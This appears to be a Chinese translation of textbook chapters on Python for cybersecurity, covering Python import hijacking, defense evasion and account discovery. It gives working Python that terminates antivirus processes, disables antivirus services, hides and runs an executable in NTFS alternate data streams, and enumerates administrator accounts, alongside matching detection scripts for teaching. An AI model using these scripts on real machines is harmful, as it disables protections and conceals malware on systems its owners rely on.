    new = [m for m in after if not m in before]
    modules = set([n.split(".")[0] for n in new])
    return modules

def findModules(imports):
    mods = {}
    path = sys.path
    path[0] = os.getcwd()
    for p in path:
        for r,d,f in os.walk(p):
            for i in imports:
                files = [file for file in f if file.startswith(i+".py")]
                for file in files:
                    filepath = os.path.join(r,file)
                    if i in mods:
                        mods[i].append(filepath)
                    else:
                        mods[i] = [filepath]
                if i in d and \
                    os.path.isfile("".join([r,i,"__init__.py"])):
                    filepath = os.path.join(r,i)
                    if i in mods:
                        mods[i].append(filepath)
                    else:
                        mods[i] = [filepath]
    return mods

imports = getImports()
modules = findModules(imports)
for m in modules:
    if len(modules[m])> 1:
        print("Duplicate versions of %s found:"%m)
        for x in set(modules[m]):
            print("\t%s" %x)
```

前面的代码示例 `PythonLibraryMismatch.py` 旨在自动化此过程。在识别出另一个模块（称为 `test.py`）导入的模块后，它会检查是否存在多个可能冲突的模块定义。

### 识别导入

此过程的第一步是确定 `test.py` 导入的模块，该模块仅包含一个用于 `win32evtlog` 的 `import` 语句。然而，在同一目录中有一个名为 `win32evtlog.py` 的文件，它打印 `Not the real win32evtlog`。由于此文件在 Python 的搜索路径中位置更高，因此它是 `test.py` 导入的内容。

前面我们讨论了简单地导入模块就会导致其运行，这包括导入其所有导入项。`getImports` 函数利用这一事实来确定 `test.py` 导入了什么。

变量 `sys.modules` 是一个包含所有导入到 Python 中的模块的字典，`sys.modules.keys()` 生成这些模块名称的列表。`getImports` 函数在导入 `test.py` 之前和之后调用此函数，以便查看导入调用带来了什么变化。

然后使用列表推导式定义变量 `new`，该推导式识别 `after` 中所有不包含在 `before` 中的成员。然而，这包含了比我们需要的多得多的数据，因为来自同一模块的不同导入（例如 `datetime.datetime` 和 `datetime.timedelta`）将被单独显示。变量 `modules` 使用列表推导式仅获取模块名称，并使用 `set` 进行去重，然后返回。

### 检测重复项

在上一节中，我们看到可以通过导入 `sys` 并查询 `sys.path` 的值来访问完整的 `PYTHONPATH`。要查找可疑模块，我们希望查看先前导入的模块是否出现在多个位置中。

`findModules` 函数使用 `os.walk` 为目录树中的每个目录生成根路径（`r`）、目录列表（`d`）和文件列表（`f`）。通过迭代 `sys.path` 中的值，我们确保看到 Python 可能正在导入的模块。

检测潜在冲突需要了解 Python 模块的工作方式。模块可以通过两种方式定义：

- 作为 Python 文件（扩展名以 `.py` 开头）
- 作为“包”，即一个以模块命名的目录，其中包含一个 `__init__.py` 文件

如果 `findModules` 找到与第一个描述匹配的文件或与第二个描述匹配的目录，它会将文件位置记录为潜在的冲突模块。

最后，模块变量应至少包含一个定义每个包的文件/包所在的目录。任何具有两个或更多位置的包都将作为潜在可疑项打印出来。

## 运行代码

在与 `test.py` 和 `win32evtlog.py` 文件相同的目录中运行代码。它应该产生如下结果（为可读性进行了编辑）：

>python PythonLibraryMismatch.py
非真实的 win32evtlog
发现重复的 test 版本：

C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\tkinter\test

C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32comext\adsi\demos\test.py

C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\tkinter\test
...
    C:\Users\hepos\Documents\Python for Cybersecurity\Chapter 6\Code\test.py
...
发现重复的 win32evtlog 版本：
    C:\Users\hepos\Documents\Freelance\Wiley\Python for Cybersecurity\Chapter 6\Code\win32evtlog.py

C:\Users\hepos\AppData\Local\Programs\Python\Python39\Lib\site-packages\win32\win32evtlog.pyd

C:\Users\hepos\AppData\Local\Programs\Python\Python39\lib\site-packages\win32\win32evtlog.pyd

由于 `test.py` 是一个（可以理解的）常见文件名，因此删除了多个条目。它出现多次并不可疑。

然而，像 `win32evtlog` 这样的模块出现多次则更为不寻常。这不是一个常见的名称，如果不是有意覆盖，其存在应被进一步调查。这可能揭示恶意模块的存在。

## 总结

在本章中，我们探讨了如何利用 Python 在计算机上实现权限提升。第一组代码示例侧重于在 Windows 注册表中生成和检测登录脚本。

本章的后半部分探讨了 Python 的 `import` 过程如何被攻击者劫持。我们创建并检测了利用 Python `import` 搜索顺序的恶意模块。

## 建议练习

- 1. 目前，`LogonScript.py` 仅启动一个命令提示符。修改脚本目标，使其执行对攻击者有用的操作。
- 2. `DetectLogonScript.py` 确定登录脚本的目标。添加代码以查看该命令当前是否在系统上运行。
- 3. 修改 `PythonLibraryMismatch.py`，以说明模块的冲突版本是否相同，或突出显示它们的差异。
- 4. `PythonLibraryMistmatch.py` 目前检测从属模块，例如 `from A import B` 中的 `B`。更新代码，使得仅当代码以 `from A import B` 形式导入时才包含从属模块。

# 第 6 章
规避防御

获取目标环境的访问权限意味着攻击者投入了大量的时间和精力。维持这种访问权限需要能够规避防御者的检测和修复。
MITRE ATT&CK 框架的防御规避战术包含 39 种技术，使其成为技术数量最多的战术。图 6.1 展示了防御规避技术的细分。

![](img/9ee6ebb7ef7c03336437471946d072b1_131_0.png)

图 6.1：MITRE ATT&CK：防御规避

在本章中，我们将重点关注防御规避战术中的两种技术。前半部分讨论通过针对防病毒程序来削弱防御，后半部分探讨使用备用数据流（ADS）来隐藏攻击创建的痕迹。
本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- DetectAntivirusService.py
- TerminateAntivirus.py
- DecoyProcess.py
- AlternateDataStreams.py
- DetectADS.py

## 削弱防御

与网络攻击生命周期的许多阶段一样，防御规避可以主动或被动地执行。削弱防御技术是主动防御规避的一个例子。
这种技术可以通过几种不同的方式来实现，针对不同的防御工具。可以通过禁用日志记录、干扰网络安全工具或以其他方式抑制防御者来削弱防御。

## 禁用防病毒软件

在本节中，我们将讨论如何通过禁用防病毒软件来削弱防御。防病毒软件的目标是识别、终止并清除系统上检测到的恶意软件。如果恶意软件能在被防病毒软件禁用之前先禁用防病毒软件，那么恶意软件就可能在没有干扰的情况下实现其目标。
在尝试禁用防病毒软件时，同时考虑短期和长期策略非常重要。短期内，终止防病毒进程可能会在重启前提供保护；然而，设置为自动运行的防病毒程序会在系统启动时被系统重新启动。完全禁用防病毒软件需要同时禁用这些自动运行功能并终止现有进程。

## 禁用防病毒软件自动运行

在[第 4 章](第 4 章)“维持持久性”中，我们讨论了存储在 Windows 注册表中的自动运行键。该章的练习演示了恶意软件如何使用这些自动运行键设置自身自动运行，以及如何检测这些潜在的恶意自动运行键。

然而，这不是程序（合法或恶意）在 Windows 中设置自身自动运行的唯一方式。另一种方式是将自身定义为服务，Windows 服务控制管理器（SCM）将在系统启动或用户登录时自动启动该服务。

这是许多防病毒程序使用的技术，这些服务定义在 `HKLM\SYSTEM\CurrentControlSet\Services`。[图 6.2](#figure-62) 显示了与 Malwarebytes 相关联的服务的注册表项。

![](img/9ee6ebb7ef7c03336437471946d072b_133_0.png)

**图 6.2：** Malwarebytes 服务注册表键

与我们之前看到的自动运行键类似，此注册表键包含要运行的可执行文件的位置。它还包含一个名为 `Start` 的值，该值告诉 SCM 应如何处理此服务（参见[表 6.1](#table-61)）。

### 表 6.1：Windows 服务启动代码

| 值 | 启动类型 | 含义 |
| :--- | :--- | :--- |
| 0x00 | 启动 | 此服务是使用启动卷设备所必需的。 |
| 0x01 | 系统 | 此服务由 I/O 子系统加载。 |
| 0x02 | 自动加载 | 服务始终被加载并运行。 |
| 0x03 | 手动 | 此服务必须由用户手动启动。 |
| 0x04 | 已禁用 | 服务已禁用，不应启动。 |

**表 6.1** 显示了这些代码的含义。在这种情况下，我们寻找的是代码 `0x02`。这是用于在系统启动/用户登录时自动加载但不属于底层系统的服务的代码。

### DetectAntivirusService.py

```python
import winreg

av_list = ["MBAM"]
reghive = winreg.HKEY_LOCAL_MACHINE
regpath = "SYSTEM\CurrentControlSet\Services"
try:
    key = winreg.OpenKey(reghive, regpath, 0, access=winreg.KEY_READ)
    numKeys = winreg.QueryInfoKey(key)[0]
    for i in range(numKeys):
        subkey = winreg.EnumKey(key, i)
        for name in av_list:
            if name in subkey:
                subPath = "%s\%s" % (regpath, subkey)
                k = winreg.OpenKey(reghive, subPath, 0, winreg.KEY_READ)
                numVals = winreg.QueryInfoKey(k)[1]
                for j in range(numVals):
                    val = winreg.EnumValue(k, j)
                    if val[0] == "Start" and val[1] == 2:
                        print("Service %s set to run automatically" % subkey)
except Exception as e:
    print(e)
```

代码示例 `DetectAntivirusService.py` 使用此信息来识别由 SCM 自动运行的防病毒服务。在这种情况下，它专门查找名为 `MBAM` 的服务（代表 Malwarebytes Anti-Malware），但 `av_list` 字段可以扩展以包含其他防病毒软件的关键词。

`DetectAntivirusService` 使用 `winreg` 库中的 `QueryInfoKey` 和 `EnumKey` 来搜索 `HKLM\SYSTEM\CurrentControlSet\Services` 下的键列表。如果某个服务与 `av_list` 变量中的关键词匹配，它将使用 `QueryInfoKey` 和 `EnumValue` 来查找此键下的 `Start` 值。如果该值等于 `0x02`，则代码打印服务的名称。

使用命令 `python DetectAntivirusService.py` 运行代码，如果系统上安装了 Malwarebytes，应产生类似于以下的结果：

## 终止进程

禁用防病毒进程的自动运行功能仅能确保其不会在系统启动或用户登录时自动运行，并不会终止当前正在运行的防病毒实例。对于当前在系统上运行的恶意软件而言，这些活跃的防病毒进程才是更大的关注点。

## TerminateAntivirus.py

```python
import psutil,os,signal

av_list = ["notepad"]

# Find and Kill Processes
for process in psutil.process_iter():
    for name in av_list:
        if name in process.name():
            os.kill(process.pid,signal.SIGTERM)
```

代码示例 `TerminateAntivirus.py` 使用 Python 的 `psutil` 模块和信号来识别并终止与防病毒程序相关的进程。Python 的 `psutil` 库中包含 `process_iter` 函数，该函数允许遍历系统当前运行的进程列表。程序会遍历此列表，并检查是否有任何进程名称与防病毒关键词列表中的名称匹配。

如果匹配，则可以使用 `signal` 库来终止该进程。在 Windows 和 Linux 中，信号允许不同进程之间进行异步通信。有几种不同的信号可以指示程序终止，包括以下几种：

- **SIGINT**：由键盘中断（如 Ctrl+C）发送。
- **SIGKILL**：强制终止目标进程。
- **SIGTERM**：请求终止目标进程，可以被捕获或忽略。允许更优雅地关闭。

不同的操作系统对信号的支持程度各不相同。在此例中，代码使用 `SIGTERM` 来请求终止目标进程。

请注意，此代码使用 `notepad` 作为目标进程的关键词。运行一个记事本或 Notepad++ 实例，然后运行该程序。这应该会导致记事本或 Notepad++ 进程被终止。

针对实际的防病毒程序运行此代码可能并不总是产生预期的结果。例如，Malwarebytes 的高级版包含自我保护功能，会阻止其以这种方式被终止。

## 创建诱饵防病毒进程

上一节讨论了应用程序如何搜索并破坏与防病毒相关的进程。这包括在 Windows 注册表中识别和禁用防病毒进程的自动运行键，以及查找并终止正在运行的防病毒进程。

作为防御者，检测和恢复对自动运行键的修改仅需对 `DetectAntivirusService` 进行轻微修改。目前，该代码搜索 `Start` 值为 `0x02` 的与防病毒相关的服务，并可以修改为将这些值设置为 `0x04` 以禁用这些服务。将这些值翻转以搜索 `Start` 值为 `0x04` 并将其设置为 `0x02`，将重新启用任何以这种方式禁用其自动运行功能的防病毒进程。

## DecoyProcess.py

```python
import signal,sys
from setproctitle import setproctitle
from time import sleep

def terminated(signum,frame):
    pass

decoy_name = "notepad"
setproctitle(decoy_name)
signal.signal(signal.SIGTERM,terminated)
signal.signal(signal.SIGINT,terminated)
siginfo = signal.sigwaitinfo({signal.SIGINT,signal.SIGTERM})
with open("terminated.txt","w+") as f:
    f.write("Process terminated by %d\n" % siginfo.si_pid)
sys.exit(0)
```

`DecoyProcess.py` 代码示例旨在解决上一节中展示的另一个威胁。`DecoyProcess` 设计为在伪装成防病毒进程时运行。它通过使用 `setproctitle` 来更改其进程名称来实现这一点。如果有任何东西试图终止该进程，代码会尝试在干净退出之前报告此尝试。

不同的操作系统对信号的实现方式不同，Windows 中 `SIGINT`、`SIGKILL` 和 `SIGTERM` 的实现与 Linux 标准不匹配。这些信号要么仅在进程内相关，要么转换为 `SIGKILL`，后者会在进程有机会捕获信号或运行代码之前终止执行。

因此，`DecoyProcess` 只能在 Linux 上有效运行。

## 捕获信号

如前所述，信号旨在允许进程之间进行异步通信。虽然存在多种具有不同用途的信号，但此处相关的三个信号是 `SIGINT`、`SIGKILL` 和 `SIGTERM`。

`DecoyProcess` 使用 Python 的 `signal` 库，通过 `signal.signal` 为某些信号定义自己的处理程序。此函数接受要监听的信号以及捕获该信号时要执行的函数作为输入。在此例中，此函数是 `terminated`，它不执行任何操作。

请注意，代码示例仅为 `SIGINT` 和 `SIGTERM` 定义了信号处理程序，而没有为 `SIGKILL` 定义。原因是这两个终止信号允许进程运行一些代码并优雅地退出。尝试捕获 `SIGKILL` 是毫无意义的，因为进程将在运行任何清理代码之前被强制终止。

定义信号处理程序后，`DecoyProcess` 调用 `sigwaitinfo`，这会导致执行停止，直到接收到 `SIGINT` 或 `SIGTERM` 信号。当这种情况发生时，进程会将终止进程的 PID 打印到 `terminated.txt` 并干净地退出。

## 运行代码

在一个终端窗口中，运行 `python DecoyProcess.py`。在同一系统的另一个终端中，运行 `python TerminateAntivirus.py`。

一旦 `TerminateAntivirus` 开始运行，`DecoyProcess` 就会停止。在其运行的目录中，应该会出现一个名为 `terminated.txt` 的文件，输出类似于以下内容：

```
$ cat terminated.txt
Process terminated by 1823
```

在此例中，`1823` 是 `TerminateAntivirus` 进程的 PID。监控此文件的脚本不仅可以检测到进程被终止（并重新启动它），还可以识别并响应终止它的恶意软件。

## 隐藏工件

如果“破坏防御”是主动防御规避技术的一个例子，那么“隐藏工件”则是一种被动技术。此技术不是直接针对目标系统上的网络安全解决方案，而是试图隐藏在攻击过程中创建的文件、进程和其他工件。

攻击可以创建各种不同的工件，例如文件、用户帐户等。在本节中，我们将重点讨论如何隐藏文件及其包含的数据，以避免被防御者检测到。

## 在备用数据流中隐藏文件

数据可以通过多种方式隐藏在 Windows 文件系统中，其有效性各不相同。例如，Windows 提供了 `hidden` 文件属性，除非设置为显示隐藏文件和文件夹，否则会阻止文件在 Windows 资源管理器中显示。

备用数据流是在 Windows 引入其新技术文件系统（NTFS）时创建的一种更有效的在 Windows 文件系统上隐藏数据的方法。ADS 的目标是提供与 Mac 的分层文件系统（HFS）及其资源分支的兼容性。

当文件被压缩和解压缩时，备用数据流不会被保留。运行以下命令以创建本示例中使用的包含 ADS 的文件：

```
echo This is a benign file> benign.txt
echo net accounts> benign.txt:commands.txt
type c:\windows\system32\notepad.exe> benign.txt:malicious.exe
echo Results:> benign.txt:results.txt
```

## 探索备用数据流

在 NTFS 中，文件由一组属性组成。默认情况下，文件包含一个未命名的属性，其中包含文件的文本。因为这些属性是根据其用途标记的，所以在某些工具中也可能显示为 `$DATA`。

在包含 `benign.txt` 的目录中打开命令提示符。使用 `dir benign.txt` 对该文件执行目录列表应产生包含以下内容的输出：

```
>dir benign.txt
...
08/12/2021  12:40 PM                24 benign.txt
              1 File(s)             24 bytes
...
```

请注意，该文件显示为包含 24 字节的数据。

现在，运行命令 `type benign.txt` 来打印文件内容，将产生以下输出：

```
>type benign.txt
This is a benign file
```

该文件包含24个字符，这对应于 `dir` 命令显示的24个字节。默认情况下，`dir` 仅查看主要数据流，其字节数基于此。

使用 `/R` 标志，`dir` 命令可以显示备用数据流。输入 `dir /R benign.txt` 应产生以下结果：

```
>dir /R benign.txt
...
08/12/2021  12:40 PM                24 benign.txt
                                    12
benign.txt:commands.txt:$DATA
                                    211,968
benign.exe:malicious.exe:$DATA
                                    11
benign.exe:results.txt:$DATA
                1 File(s)             24 bytes
...
```

现在，我们看到 `benign.txt` 文件中存在三个额外的数据流。`malicious.exe` 流比原始文件大得多，但 `dir` 仍然报告单个文件包含24个字节。

`type` 命令无法打印备用数据流的内容，但记事本可以打开它们。输入命令 `notepad benign.txt:commands.txt` 会打开一个记事本窗口，其中包含命令 `net accounts`。此终端命令打印出系统中存在的用户账户信息。

## Python 中的备用数据流

我们已经看到文件 `benign.txt` 隐藏了几个不同的数据流。这里的 Python 代码示例 `AlternateDataStreams.py` 旨在利用这些数据流：

### AlternateDataStreams.py

```python
import os

def buildADSFilename(filename,streamname):
    return filename+":"+streamname

decoy = "benign.txt"
resultfile = buildADSFilename(decoy,"results.txt")
commandfile = buildADSFilename(decoy,"commands.txt")

# Run commands from file
with open(commandfile,"r") as c:
    for line in c:
        os.system(line.strip() + ">> " + resultfile)

# Run executable
exefile = "malicious.exe"
exepath = os.path.join(os.getcwd(),buildADSFilename(decoy,exefile))
os.system("wmic process call create "+exepath)
```

正如我们在本章前面使用 `dir` 和 `notepad` 所看到的，可以通过将基础文件的名称与流的名称组合（使用冒号作为分隔符）来访问备用数据流。前面代码中显示的 `buildADSFilename` 函数对传递给它的任何文件和流名称执行此操作。

在调查 `commands.txt` 流时，我们看到它包含 `net accounts` 终端命令。此 Python 文件打开此流，并使用 `os.system` 运行其中包含的命令，将结果打印到 `results.txt` 流。

`benign.txt` 文件还包含一个名为 `malicious.exe` 的可执行文件流。使用 `os.system` 函数和 Windows 管理工具命令行实用程序，Python 可以创建一个运行此可执行文件代码的进程。

## 运行代码

此 Python 文件不执行任何特权操作，也不需要特殊权限。使用 `python AlternateDataStreams.py` 运行它将在终端中产生一些输出，报告调用 `wmic process call create` 的结果。

运行代码后，任务栏中应可见一个 `notepad` 实例。这是使用 WMIC 启动的“恶意”可执行文件，但此程序也可用于传递恶意软件。通过将数据隐藏在备用数据流中并从单独的 Python 文件运行它，恶意软件变得更难检测。

现在，运行命令 `dir /R benign.txt`。这应产生与以下类似的结果：

```
>dir /R benign.txt
...
08/15/2021  09:52 AM                24 benign.txt
                                    15
benign.txt:commands.txt:$DATA
                               211,968
benign.txt:malicious.exe:$DATA
                                   587
benign.txt:results.txt:$DATA
              1 File(s)             24 bytes
...
```

请注意，`results.txt` 流现在具有更大的文件大小。使用 `notepad benign.txt:results.txt` 打开它应显示 `net accounts` 命令返回的结果。

## 检测备用数据流

备用数据流可用于合法目的。例如，从互联网下载的 PDF 通常具有 `Zone.Identifier` 流，用于标识 PDF 的来源。

然而，备用数据流也可能是恶意的。此外，如上一节中对 `dir` 和 `type` 的调用所示，备用数据流在 Windows 命令行实用程序中的支持不一致，使其更难以检测和监控。

### DetectADS.py

```python
import os,re,subprocess

def findADS(d):
    for dirpath,dirnames,filenames in os.walk(d):
        for file in filenames:
            filename = os.path.join(dirpath,file)
            cmd = "Get-Item -path "+ filename + " -stream * "
            cmd += "| Format-Table -Property \"Stream\" \n                    -HideTableHeaders"
            results = subprocess.run([
                "powershell",
                "-Command",
                cmd],capture_output=True)
            streams = results.stdout.decode("utf-8").split("\r\n")
            streams = [s.strip() for s in streams]
            streams = [s for s in streams if len(s)> 1]
            if len(streams)> 1:
                print("ADS detected for %s" % filename)
                for s in streams[1:]:
                    print("\t%s" % s)

findADS(".")
```

代码示例 `DetectADS.py` 旨在搜索指定目录中是否存在备用数据流。为此，它使用 Windows PowerShell 列出文件的流，然后从输出中解析流名称。

## 使用 Python 遍历目录

在目录中有效搜索备用数据流需要能够执行递归目录遍历。如果代码仅查看顶级目录中的文件，则很容易遗漏某些内容，或者需要为每个子目录独立运行。

我们不必手动编写递归搜索，而是可以使用 `os.walk`。给定一个根目录，`walk` 函数为树中的每个子目录生成一个包含三个结果的元组：

- **dirpath**：当前正在搜索的目录
- **dirnames**：此目录中的子目录列表
- **filenames**：此目录中的文件列表

通过迭代 `os.walk` 每个结果元组中的文件列表，我们可以检查每个文件是否存在备用数据流。要获取完整的文件名，我们需要使用 `os.path.join` 将其与 `dirpath` 的值组合，该函数为操作系统插入适当的分隔符（Windows 中为 \）。

## 使用 PowerShell 检测备用数据流

顾名思义，Windows PowerShell 是 Windows 终端或 shell 的更强大版本。可以在 Windows 开始菜单中的 Windows PowerShell 下找到它。

`DetectADS` 使用 PowerShell 中的 `Get-Item` 实用程序，并提供以下参数：

- **-path**：指定要检查的文件。
- **-stream**：使用 * 传递此参数表示列出所有流。

在 PowerShell 中为 `benign.txt` 运行此命令应产生与以下类似的结果：

```
> Get-Item -path benign.txt -stream *

PSPath                : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt::$DATA
PSParentPath          : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName           : benign.txt::$DATA
PSDrive               : C
PSProvider            : Microsoft.PowerShell.Core\FileSystem
PSIsContainer         : False
FileName              : C:\Users\hepos\Downloads\benign.txt
Stream                : ::$DATA
Length                : 21

PSPath                : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:commands.txt
PSParentPath          : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName           : benign.txt:commands.txt
PSDrive               : C
PSProvider            : Microsoft.PowerShell.Core\FileSystem
PSIsContainer         : False
FileName              : C:\Users\hepos\Downloads\benign.txt
Stream                : commands.txt
Length                : 12

PSPath                : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:malicious.exe
PSParentPath          : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads
PSChildName           : benign.txt:malicious.exe
PSDrive               : C
PSProvider            : Microsoft.PowerShell.Core\FileSystem
PSIsContainer         : False
FileName              : C:\Users\hepos\Downloads\benign.txt
Stream                : malicious.exe
Length                : 881552

PSPath                : Microsoft.PowerShell.Core\FileSystem::C:\Users\hepos\Downloads\benign.txt:results.txt
```

## 解析 PowerShell 输出

PowerShell 还提供了一个名为 `Format-Table` 的命令，它允许我们定义输出的格式。代码使用命令 `Format-Table -Property "Stream" -HideTableHeaders` 来仅打印文件中每个流的 `Stream` 属性。

在 PowerShell 中输入 `Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders` 来运行完整命令。这应该会产生以下结果：

```
> Get-Item -path benign.txt -stream * | Format-Table -Property "Stream" -HideTableHeaders

:$DATA
commands.txt
malicious.exe
results.txt
```

可以使用以下代码在 Python 中轻松解析这些数据：

```
streams = results.stdout.decode("utf-8").split("\r\n")
streams = [s.strip() for s in streams]
streams = [s for s in streams if len(s)> 1]
```

这段代码将命令的输出解码为字符串，并按行分割（基于 `\r\n`）。第一个列表推导式去除空白字符，第二个则删除空字符串。

每个文件都会有一个名为 `$DATA` 的默认流，其中包含文件的文本内容。如果 `streams` 的长度大于一（即它包含的不止是这个默认流），那么程序就会打印其他备用数据流的名称。

## 运行代码

我们知道文件 `benign.txt` 包含 ADS，但这段 Python 代码执行的是更通用的搜索。在包含 `benign.txt` 的目录树中运行它，应该会产生类似以下的结果：

```
>python DetectADS.py
...
ADS detected for .\benign.txt
    commands.txt
    malicious.exe
    results.txt
...
```

在这里，我们看到代码正确识别了附加到 `benign.txt` 的 ADS，这些 ADS 的存在和名称值得进一步调查。根据运行代码的目录树内容，你可能会看到其他具有备用数据流的文件，例如下载的 PDF 文件的 `Zone.Identifier`。

## 总结

本章探讨了攻击者在目标系统上规避防御的各种方式。这包括主动技术（如破坏防病毒程序）和被动技术（如隐藏痕迹）。

本章前半部分展示了如何使用 Python 来禁用防病毒程序，以及如何使用它来检测这些技术。后半部分的演示利用了备用数据流来隐藏数据和可执行文件，并展示了如何使用 Python 搜索 ADS 的存在。

## 建议练习

1.  修改 `DetectAntivirusService.py`，通过将其 `Start` 值设置为 `0x04` 来禁用检测到的服务。
2.  重写 `DetectAntivirusService.py`，使其为防御者服务。
3.  在这个重写的文件中添加代码，以检查防病毒软件是否正在运行，如果未运行则启动它。
4.  编写一个 Python 脚本，监控 `terminated.txt` 文件，查看诱饵进程是否已被终止，如果已终止则重新启动它。

# 第 8 章
## 执行发现

MITRE ATT&CK 框架的 Pre-ATT&CK 战术讨论了如何在攻击准备阶段收集有关目标环境的信息。然而，从目标网络外部可获得的信息可能有限。

MITRE ATT&CK 的发现战术讨论了从目标环境内部收集信息的方法。该战术包括 27 种技术，如图 8.1 所示。

![图 8.1：MITRE ATT&CK：发现](img/9ee6ebb7ef7c03336437471946d072b1_150_0.png)

在本章中，我们将重点收集有关目标机器上用户账户和文件的信息。本章第一部分讨论了如何通过 MITRE ATT&CK 的账户发现技术收集有关用户账户的情报，以及如何检测这种收集行为。第二部分探讨了如何作为文件和目录发现技术的一部分，在文件中识别有价值的数据，以及如何检测这种数据收集行为。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- UserDiscovery.py
- LastLogin.py
- DetectAdminLogin.py
- FileDiscovery.py
- MonitorDecoyContent.py
- CreateDecoyContent.py

## 账户发现

访问用户账户对于攻击者扩展其对目标环境的访问权限并实现其总体目标至关重要。为了获得这些用户账户的访问权限，攻击者首先需要发现它们的存在，并收集足够的信息以发起智能攻击。

## 收集用户账户数据

在 Windows 或 *nix 系统上，有关用户账户的数据不被视为敏感信息。任何用户账户都可以收集系统上所有账户的高级信息，这使得攻击者很容易收集有价值的数据。

## UserDiscovery.py

```python
import os,wmi

w = wmi.WMI()

# Get list of Administrator Accounts
admins = None
for group in w.Win32_Group():
    if group.Name == "Administrators":
        users = group.associators(wmi_result_class="Win32_UserAccount")
        admins = [a.Name for a in users]
# List user accounts on device
for user in w.Win32_UserAccount():
    print("Username: %s" % user.Name)
    print("Administrator: %s" % (user.Name in admins))
    print("Disabled: %s" % user.Disabled)
    print("Domain: %s" % user.Domain)
    print("Local: %s" % user.LocalAccount)
    print("Password Changeable: %s" % user.PasswordChangeable)
    print("Password Expires: %s" % user.PasswordExpires)
    print("Password Required: %s" % user.PasswordRequired)
    print("\n")

# Print Windows Password Policy
print("Password Policy:")
print(os.system("net accounts"))
```

代码示例 `UserDiscovery.py` 从被入侵的系统中收集几种不同类型的账户数据。它使用一些内置的 Windows 实用程序，为每个用户账户构建高级配置文件，并收集有关系统密码策略的信息。

## 识别管理员账户

Windows 使用组的概念来管理操作系统内的访问和权限。可以使用以下代码在 Python 中访问 Windows 机器上的组列表：

```python
import wmi
w = wmi.WMI()
for group in w.Win32_Group():
    print(group.Name)
```

运行此代码应产生类似以下的结果：

- Administrators
- Device Owners
- Distributed COM Users
- Event Log Readers
- Guests
- Hyper-V Administrators
- IIS_IUSRS
- Performance Log Users
- Performance Monitor Users
- Remote Management Users
- System Managed Accounts Group
- Users

请注意，`Administrators` 是列出的组之一。`UserDiscovery` 利用这一事实来获取本地系统上的管理员账户列表。识别出 Administrators 组后，调用 `group.associators(wmi_result_class="Win32_UserAccount")` 可提供具有管理员级别访问权限的用户账户列表。然后，代码收集每个用户的名称，以便与其他账户信息结合，如下一节所示。

## 收集用户账户信息

前面的示例使用 `wmi` 模块的 `Win32_Group` 函数来列出组名。一个类似的函数（`Win32_UserAccount`）可用于列出系统上的用户账户。在 PowerShell 中，等效的代码是 `Get-WmiObject Win32_UserAccount | Select-Object *`。

遍历用户账户列表可为每个账户提供多个属性，包括以下内容：

- AccountType
- Caption
- Description
- Disabled
- Domain
- FullName
- InstallDate
- LocalAccount

+   - 锁定
- 名称
- 可更改密码
- 密码过期
- 密码必需
- SID
- SID 类型
- 状态

该代码会打印这些属性中的几个值，以及账户是否具有管理员权限（基于本章前一节检索到的信息）。

## 访问 Windows 密码策略

密码策略可以为攻击者提供宝贵的信息。例如，了解最小密码长度为八个字符可以显著加快密码破解速度，因为无需测试更短的密码选项，而且大多数用户的密码恰好是八个字符。

在 Windows 上，可以通过 `net accounts` 命令获取密码策略信息。该代码使用 `os.system` 运行此命令，并将结果打印到终端。

## 运行代码

运行代码以产生类似以下的结果。为简洁起见，输出被截断。

```
>python UserDiscovery.py
Username: Administrator
Administrator: True
Disabled: True
Domain: DESKTOP-R40BBJ1
Local: True
Password Changeable: True
Password Expires: False
Password Required: True

Username: DefaultAccount
Administrator: False
Disabled: True
Domain: DESKTOP-R40BBJ1
Local: True
Password Changeable: True
Password Expires: False
Password Required: False

...

Password Policy:
Force user logoff how long after time expires?: Never
Minimum password age (days): 0
Maximum password age (days): 42
Minimum password length: 0
Length of password history maintained: None
Lockout threshold: Never
Lockout duration (minutes): 30
Lockout observation window (minutes): 30
Computer role:
WORKSTATION
The command completed successfully.
```

这些结果可以识别哪些账户是活动的，以及它们是域账户还是本地账户。这两个事实在选择用于密码猜测攻击的目标账户时都很有用。

此外，关于计算机密码策略的信息可以帮助指导密码猜测攻击。例如，如果密码在一定天数后被强制重置，这可能意味着暴力密码猜测攻击不可行，因为它无法及时完成。

## 监控用户账户

上一节演示的技术都利用了合法的 Windows 功能。这使得这些技术难以检测或预防。对于用户账户监控，更好的方法是寻找攻击者利用他们收集到的信息的实例。

## 监控最后登录时间

诱饵账户是检测入侵的有用工具，因为没有合法理由让用户访问它们。如果对诱饵账户进行了访问尝试，那么它自动就是可疑的。

### LastLogin.py

```
from subprocess import check_output
import re

def checkLastLogin(user):
    res = check_output("net user "+user)
    logon = re.findall("Last logon\s*([^\r\n]+)",res.decode("utf-8"))[0]
    if logon != "Never":
        print("%s last logged in %s" % (user,logon))

decoyAccounts = ["tester","testuser"]
for user in decoyAccounts:
    checkLastLogin(user)
```

代码示例 `LastLogin.py` 使用 `subprocess` 模块运行 Windows 的 `net user` 命令。该命令的输出中包含给定账户的上次成功登录时间。
使用正则表达式，我们可以解析出这个 `Last logon` 字段。使用的正则表达式是 `Last logon\s*([^\r\n]+)`。它查找字符串 `Last logon`，后跟空白字符（`\s*`），最后是除换行符以外的任何内容。这最后一部分包含上次登录的时间，并被捕获到 logon 变量中。

从未被访问过的账户的上次登录时间将显示为 `Never`。如果诱饵账户之一不是这种情况，则会打印该账户的上次登录时间。

## 监控管理员登录尝试

`UserDiscovery` 收集的账户属性之一是账户是否属于 `Administrators` 组。这很有趣，因为管理员在系统上拥有广泛的访问权限。

具有特殊权限的账户的登录由 Windows 事件 4672 跟踪。[图 8.2](#) 显示了此事件的示例。

![](img/9ee6ebb7ef7c03336437471946d072b1_158_0.png)

**图 8.2：** 特殊登录事件示例

